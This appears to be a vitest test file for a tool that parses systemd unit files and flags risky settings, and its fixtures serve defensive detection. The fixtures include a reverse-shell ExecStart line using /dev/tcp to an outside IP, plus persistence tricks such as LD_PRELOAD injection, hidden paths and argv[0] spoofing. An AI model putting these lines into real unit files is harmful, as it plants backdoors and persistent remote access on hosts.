import { describe, expect, it } from 'vitest';
import { severityRank } from './commandRules';
import { analyzeUnit, parseSpan, parseUnit, UNIT_RULES, type UnitScope } from './systemd';

const lines = (s: string) => s.split('\n');
const parse = (s: string) => parseUnit(lines(s));
const analyze = (s: string, scope: UnitScope = 'system') => analyzeUnit(parse(s), scope);
const rulesAt = (s: string, line: number, scope: UnitScope = 'system') => (analyze(s, scope).findings.get(line) ?? []).map((f) => f.rule);
const allRules = (s: string, scope: UnitScope = 'system') => [...analyze(s, scope).findings.values()].flat().map((f) => f.rule);
const svc = (body: string) => `[Service]\n${body}`;

describe('parseSpan', () => {
  it.each([
    ['30s', 30],
    ['5min', 300],
    ['1h 30min', 5400],
    ['1h30min', 5400],
    ['90', 90],
    ['1.5h', 5400],
    ['100ms', 0.1],
    ['2d', 172800],
    ['1w', 604800],
    ['2 minutes', 120],
  ])('%s -> %s seconds', (text, want) => {
    expect(parseSpan(text)).toBeCloseTo(want, 6);
  });
  it.each(['', 'abc', '5 fortnights', '1h xyz'])('%j is not understood', (text) => {
    expect(parseSpan(text)).toBeNull();
  });
});

describe('parseUnit', () => {
  const FILE = `# a comment
[Unit]
Description=My App
; another comment

[Service]
Type=simple
ExecStart=/usr/bin/node /opt/app/server.js
Environment=A=b C=d
[Install]
WantedBy=multi-user.target`;

  it('reads sections and directives with their line numbers', () => {
    const p = parse(FILE);
    expect(p.kind).toBe('service');
    expect(p.sections).toEqual([{ name: 'Unit', line: 2 }, { name: 'Service', line: 6 }, { name: 'Install', line: 10 }]);
    expect(p.directives.map((d) => [d.section, d.key, d.value, d.line])).toEqual([
      ['Unit', 'Description', 'My App', 3],
      ['Service', 'Type', 'simple', 7],
      ['Service', 'ExecStart', '/usr/bin/node /opt/app/server.js', 8],
      ['Service', 'Environment', 'A=b C=d', 9],
      ['Install', 'WantedBy', 'multi-user.target', 11],
    ]);
    expect(p.comments).toBe(2);
    expect(p.blankLines).toBe(1);
    expect(p.lines).toBe(11);
    expect(p.invalid).toEqual([]);
  });

  it('splits exec prefixes from the command and counts resets', () => {
    const p = parse(svc('ExecStart=\nExecStart=-/bin/false\nExecStartPre=+@/bin/x name arg\nExecStop=!!/bin/y\nExecReload=/bin/kill -s HUP $MAINPID'));
    expect(p.resets).toBe(1);
    expect(p.execs.map((e) => [e.key, e.prefix, e.command, e.line])).toEqual([
      ['ExecStart', '-', '/bin/false', 3],
      ['ExecStartPre', '+@', '/bin/x name arg', 4],
      ['ExecStop', '!!', '/bin/y', 5],
      ['ExecReload', '', '/bin/kill -s HUP $MAINPID', 6],
    ]);
  });

  it('joins lines that end with a backslash, but not comments', () => {
    const p = parse(svc('ExecStart=/bin/echo a\\\n   b \\\n  c\n# note \\\nRestart=always'));
    expect(p.execs[0].command).toBe('/bin/echo a b c');
    expect(p.directives.map((d) => d.key)).toEqual(['ExecStart', 'Restart']);
    expect(p.comments).toBe(1);
    expect(p.directives[1].line).toBe(6);
  });

  it('lists lines it cannot read', () => {
    const p = parse('Key=before\n[Service]\ngarbage line\nExecStart=/bin/x');
    expect(p.invalid.map((i) => [i.line, i.reason.slice(0, 12)])).toEqual([[1, 'assignment b'], [3, 'neither a [S']]);
    expect(p.directives).toHaveLength(1);
  });

  it.each([
    ['[Service]\nExecStart=/x', 'service'],
    ['[Timer]\nOnBootSec=1min', 'timer'],
    ['[Socket]\nListenStream=22', 'socket'],
    ['[Path]\nPathExists=/x', 'path'],
    ['[Mount]\nWhat=/dev/x', 'other'],
    ['[Unit]\nDescription=x\n[Service]\nExecStart=/x\n[Timer]\nOnBootSec=1', 'service'],
  ])('kind of %j is %s', (text, kind) => {
    expect(parse(text).kind).toBe(kind);
  });

  it('strips a byte-order mark', () => {
    expect(parseUnit(['\ufeff[Service]', 'ExecStart=/bin/x']).sections[0].name).toBe('Service');
  });
});

describe('analyzeUnit: summary', () => {
  it('summarises a service', () => {
    const a = analyze(`[Unit]
Description=My App
[Service]
Type=notify
User=app
Group=apps
Restart=on-failure
RestartSec=10
ExecStart=/usr/bin/node /opt/app/server.js
Environment=NODE_ENV=production
EnvironmentFile=-/etc/app/env
[Install]
WantedBy=multi-user.target graphical.target`);
    expect(a.summary).toMatchObject({ description: 'My App', runsAs: 'app', user: 'app', group: 'apps', type: 'notify', restart: 'on-failure', restartSec: '10', wantedBy: ['multi-user.target', 'graphical.target'], environment: ['NODE_ENV=production'], environmentFiles: ['-/etc/app/env'] });
  });

  it('says root when no user is given, and names a user unit', () => {
    expect(analyze(svc('ExecStart=/bin/x')).summary.runsAs).toContain('root');
    expect(analyze(svc('User=root\nExecStart=/bin/x')).summary.runsAs).toBe('root');
    expect(analyze(svc('ExecStart=/bin/x'), 'user').summary.runsAs).toContain('user unit');
    expect(analyze(svc('DynamicUser=yes\nExecStart=/bin/x')).summary.runsAs).toBe('a dynamic user');
  });

  it('summarises a timer and a socket', () => {
    const t = analyze('[Timer]\nOnCalendar=*-*-* 03:00:00\nOnBootSec=5min\nOnUnitActiveSec=1h\nPersistent=true\nUnit=job.service').summary.timer;
    expect(t).toEqual({ calendar: ['*-*-* 03:00:00'], afterBoot: ['OnBootSec=5min'], interval: ['OnUnitActiveSec=1h'], persistent: 'true', unit: 'job.service' });
    const s = analyze('[Socket]\nListenStream=0.0.0.0:4444\nAccept=yes').summary;
    expect(s.listen).toEqual(['ListenStream=0.0.0.0:4444']);
    expect(s.accept).toBe('yes');
  });
});

describe('analyzeUnit: command findings', () => {
  it('flags a reverse shell on its own line and counts it', () => {
    const text = svc(`ExecStart=/bin/sh -c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'\nRestart=always\nRestartSec=3`);
    const a = analyze(text);
    expect(a.findings.get(2)?.[0].rule).toBe('reverse-shell');
    expect(a.findings.get(3)?.map((f) => f.rule)).toEqual(['unit-respawn']);
    expect(a.rules[0].rule).toBe('reverse-shell');
    expect(a.flagged).toBe(1);
    expect(a.bySeverity.critical).toBe(1);
  });

  it('does not apply shell-only rules to Exec lines', () => {
    expect(allRules(svc('ExecStart=/usr/bin/crontab -e'))).not.toContain('cron-persistence');
    expect(allRules(svc('ExecStart=/bin/systemctl enable x'))).not.toContain('service-enable');
  });

  it('counts exec lines that were cut at the rule limit', () => {
    expect(analyze(svc(`ExecStart=/bin/echo ${'a'.repeat(5000)}`)).truncated).toBe(1);
  });
});

describe('analyzeUnit: unit rules', () => {
  it('root running a file others can change', () => {
    expect(rulesAt(svc('ExecStart=/tmp/update'), 2)).toContain('unit-exec-writable-path');
    expect(rulesAt(svc('ExecStart=/home/bob/run.sh'), 2)).toContain('unit-exec-writable-path');
    expect(rulesAt(svc('ExecStart=/usr/bin/python3 /home/bob/run.py'), 2)).toContain('unit-exec-writable-path');
    expect(rulesAt(svc('User=root\nExecStart=/home/bob/run.sh'), 3)).toContain('unit-exec-writable-path');
    expect(rulesAt(svc('User=bob\nExecStart=/home/bob/run.sh'), 3)).not.toContain('unit-exec-writable-path');
    expect(rulesAt(svc('DynamicUser=yes\nExecStart=/home/bob/run.sh'), 3)).not.toContain('unit-exec-writable-path');
    expect(rulesAt(svc('ExecStart=/home/bob/run.sh'), 2, 'user')).not.toContain('unit-exec-writable-path');
    expect(rulesAt(svc('ExecStart=%h/bin/run'), 2)).toContain('unit-exec-writable-path');
    expect(rulesAt(svc('ExecStart=/usr/bin/rsync /home/bob/ /backup/'), 2)).not.toContain('unit-exec-writable-path');
    expect(rulesAt(svc('ExecStart=/usr/local/bin/app'), 2)).not.toContain('unit-exec-writable-path');
  });

  it('hidden paths', () => {
    expect(rulesAt(svc('ExecStart=/usr/lib/.sys/update'), 2)).toContain('unit-hidden-path');
    expect(rulesAt(svc('ExecStart=/opt/.x'), 2)).toContain('unit-hidden-path');
    expect(rulesAt(svc('ExecStart=/bin/bash /var/tmp/.c/run.sh'), 2)).toContain('unit-hidden-path');
    expect(rulesAt(svc('ExecStart=/home/u/.local/bin/tool'), 2)).not.toContain('unit-hidden-path');
    expect(rulesAt(svc('ExecStart=/usr/bin/tool --conf /etc/.hidden'), 2)).not.toContain('unit-hidden-path');
  });

  it('argv[0] override', () => {
    expect(rulesAt(svc('ExecStart=@/usr/bin/foo sshd -D'), 2)).toContain('unit-argv0');
    expect(rulesAt(svc('ExecStart=-/usr/bin/foo -D'), 2)).not.toContain('unit-argv0');
    expect(rulesAt(svc('ExecStart=/usr/bin/foo -D'), 2)).not.toContain('unit-argv0');
  });

  it('full-privilege prefix only matters when User= is set', () => {
    expect(rulesAt(svc('User=app\nExecStartPre=+/bin/mkdir /run/app'), 3)).toContain('unit-exec-full-privileges');
    expect(rulesAt(svc('DynamicUser=yes\nExecStartPre=+/bin/mkdir /run/app'), 3)).toContain('unit-exec-full-privileges');
    expect(rulesAt(svc('ExecStartPre=+/bin/mkdir /run/app'), 2)).not.toContain('unit-exec-full-privileges');
    expect(rulesAt(svc('User=root\nExecStartPre=+/bin/mkdir /run/app'), 3)).not.toContain('unit-exec-full-privileges');
    expect(rulesAt(svc('User=app\nExecStartPre=/bin/mkdir /run/app'), 3)).not.toContain('unit-exec-full-privileges');
  });

  it('capabilities', () => {
    expect(rulesAt(svc('AmbientCapabilities=CAP_SYS_ADMIN CAP_NET_RAW'), 2)).toContain('unit-capabilities');
    expect(rulesAt(svc('AmbientCapabilities=CAP_SETUID'), 2)).toContain('unit-capabilities');
    expect(rulesAt(svc('AmbientCapabilities=~CAP_SYS_BOOT'), 2)).toContain('unit-capabilities');
    expect(rulesAt(svc('AmbientCapabilities=CAP_NET_BIND_SERVICE'), 2)).not.toContain('unit-capabilities');
    expect(rulesAt(svc('CapabilityBoundingSet=CAP_SYS_ADMIN'), 2)).not.toContain('unit-capabilities');
  });

  it('environment', () => {
    expect(rulesAt(svc('Environment=LD_PRELOAD=/tmp/x.so'), 2)).toContain('unit-env-preload');
    expect(rulesAt(svc('Environment="A=1" "LD_PRELOAD=/lib/x.so"'), 2)).toContain('unit-env-preload');
    expect(rulesAt(svc('Environment=LD_AUDIT=/lib/x.so'), 2)).toContain('unit-env-preload');
    expect(rulesAt(svc('Environment=MYLD_PRELOAD=x'), 2)).not.toContain('unit-env-preload');
    expect(rulesAt(svc('Environment=LD_PRELOAD='), 2)).not.toContain('unit-env-preload');
    expect(rulesAt(svc('Environment=LD_LIBRARY_PATH=/tmp/x:/usr/lib'), 2)).toContain('unit-env-library-path');
    expect(rulesAt(svc('Environment=LD_LIBRARY_PATH=.'), 2)).toContain('unit-env-library-path');
    expect(rulesAt(svc('Environment=LD_LIBRARY_PATH=/opt/app/lib'), 2)).not.toContain('unit-env-library-path');
    expect(rulesAt(svc('EnvironmentFile=-/home/app/env'), 2)).toContain('unit-envfile-writable');
    expect(rulesAt(svc('EnvironmentFile=/tmp/env'), 2)).toContain('unit-envfile-writable');
    expect(rulesAt(svc('EnvironmentFile=/etc/app/env'), 2)).not.toContain('unit-envfile-writable');
  });

  it('respawn', () => {
    expect(rulesAt(svc('Restart=always'), 2)).toContain('unit-respawn');
    expect(rulesAt(svc('Restart=always\nRestartSec=30'), 2)).toContain('unit-respawn');
    expect(rulesAt(svc('Restart=on-failure'), 2)).toContain('unit-respawn');
    expect(rulesAt(svc('Restart=on-failure\nRestartSec=5'), 2)).toContain('unit-respawn');
    expect(rulesAt(svc('RestartSec=1\nRestart=on-failure'), 3)).toContain('unit-respawn');
    expect(rulesAt(svc('Restart=on-failure\nRestartSec=10'), 2)).not.toContain('unit-respawn');
    expect(rulesAt(svc('Restart=no'), 2)).not.toContain('unit-respawn');
  });

  it('timers', () => {
    const t = (v: string) => allRules(`[Timer]\n${v}`);
    expect(t('OnUnitActiveSec=30s')).toContain('unit-timer-frequent');
    expect(t('OnUnitActiveSec=1min')).toContain('unit-timer-frequent');
    expect(t('OnUnitInactiveSec=10s')).toContain('unit-timer-frequent');
    expect(t('OnCalendar=minutely')).toContain('unit-timer-frequent');
    expect(t('OnCalendar=*:*:00')).toContain('unit-timer-frequent');
    expect(t('OnCalendar=*-*-* *:*:00')).toContain('unit-timer-frequent');
    expect(t('OnCalendar=*:0/1')).toContain('unit-timer-frequent');
    expect(t('OnUnitActiveSec=2min')).not.toContain('unit-timer-frequent');
    expect(t('OnBootSec=30s')).not.toContain('unit-timer-frequent');
    expect(t('OnCalendar=daily')).not.toContain('unit-timer-frequent');
    expect(t('OnCalendar=hourly')).not.toContain('unit-timer-frequent');
    expect(t('OnCalendar=*:0/15')).not.toContain('unit-timer-frequent');
    expect(t('OnCalendar=*-*-* 03:00:00')).not.toContain('unit-timer-frequent');
  });

  it('listening sockets', () => {
    expect(allRules('[Socket]\nListenStream=4444')).toContain('unit-socket-listen');
    expect(allRules('[Socket]\nListenDatagram=0.0.0.0:53')).toContain('unit-socket-listen');
    expect(allRules('[Socket]\nSocketMode=0600')).not.toContain('unit-socket-listen');
  });
});

describe('analyzeUnit: ordinary units', () => {
  const NGINX = `[Unit]
Description=A high performance web server and a reverse proxy server
After=network-online.target remote-fs.target nss-lookup.target
Wants=network-online.target

[Service]
Type=forking
PIDFile=/run/nginx.pid
ExecStartPre=/usr/sbin/nginx -t -q -g 'daemon on; master_process on;'
ExecStart=/usr/sbin/nginx -g 'daemon on; master_process on;'
ExecReload=/usr/sbin/nginx -g 'daemon on; master_process on;' -s reload
ExecStop=-/sbin/start-stop-daemon --quiet --stop --retry QUIT/5 --pidfile /run/nginx.pid
TimeoutStopSec=5
KillMode=mixed

[Install]
WantedBy=multi-user.target`;
  const APP = `[Unit]
Description=My App
After=network.target

[Service]
User=app
Group=app
WorkingDirectory=/opt/app
ExecStart=/usr/bin/node /opt/app/server.js
Restart=on-failure
RestartSec=10
Environment=NODE_ENV=production
AmbientCapabilities=CAP_NET_BIND_SERVICE

[Install]
WantedBy=multi-user.target`;
  const BACKUP = `[Unit]
Description=Nightly backup

[Service]
Type=oneshot
ExecStart=/usr/local/bin/backup.sh --target /srv/backup`;
  const TIMER = `[Unit]
Description=Nightly backup timer

[Timer]
OnCalendar=*-*-* 02:30:00
Persistent=true

[Install]
WantedBy=timers.target`;

  it.each([['nginx', NGINX], ['app', APP], ['backup', BACKUP], ['timer', TIMER]])('%s raises no finding of medium severity or higher', (_n, text) => {
    const a = analyze(text);
    expect(a.parse.invalid).toEqual([]);
    for (const [line, list] of a.findings) for (const f of list) expect(severityRank(f.severity), `line ${line}: ${f.rule}`).toBeLessThan(severityRank('medium'));
  });
});

describe('rule catalogue', () => {
  it('has complete, unique descriptions', () => {
    expect(new Set(UNIT_RULES.map((r) => r.id)).size).toBe(UNIT_RULES.length);
    for (const r of UNIT_RULES) {
      expect(r.id.startsWith('unit-')).toBe(true);
      expect(r.title.length).toBeGreaterThan(5);
      expect(r.why.length).toBeGreaterThan(20);
      expect(r.benign.length).toBeGreaterThan(5);
    }
  });
});

describe('hostile input', () => {
  it.each([
    ['continuations', 'ExecStart=/bin/x \\\n'.repeat(50_000)],
    ['backslash lines', '[Service]\n' + 'a\\\n'.repeat(50_000)],
    ['many directives', '[Service]\n' + 'Environment=A=b\n'.repeat(50_000)],
    ['long value', `[Service]\nExecStart=${'a b '.repeat(100_000)}`],
    ['many sections', '[S]\n'.repeat(100_000)],
    ['blanks', '\n'.repeat(200_000)],
    ['equals', `[Service]\n${'='.repeat(200_000)}`],
    ['timer span', `[Timer]\nOnUnitActiveSec=${'1h '.repeat(50_000)}`],
  ])('%s', (_n, text) => {
    const t0 = performance.now();
    analyze(text);
    expect(performance.now() - t0).toBeLessThan(2000);
  });
});
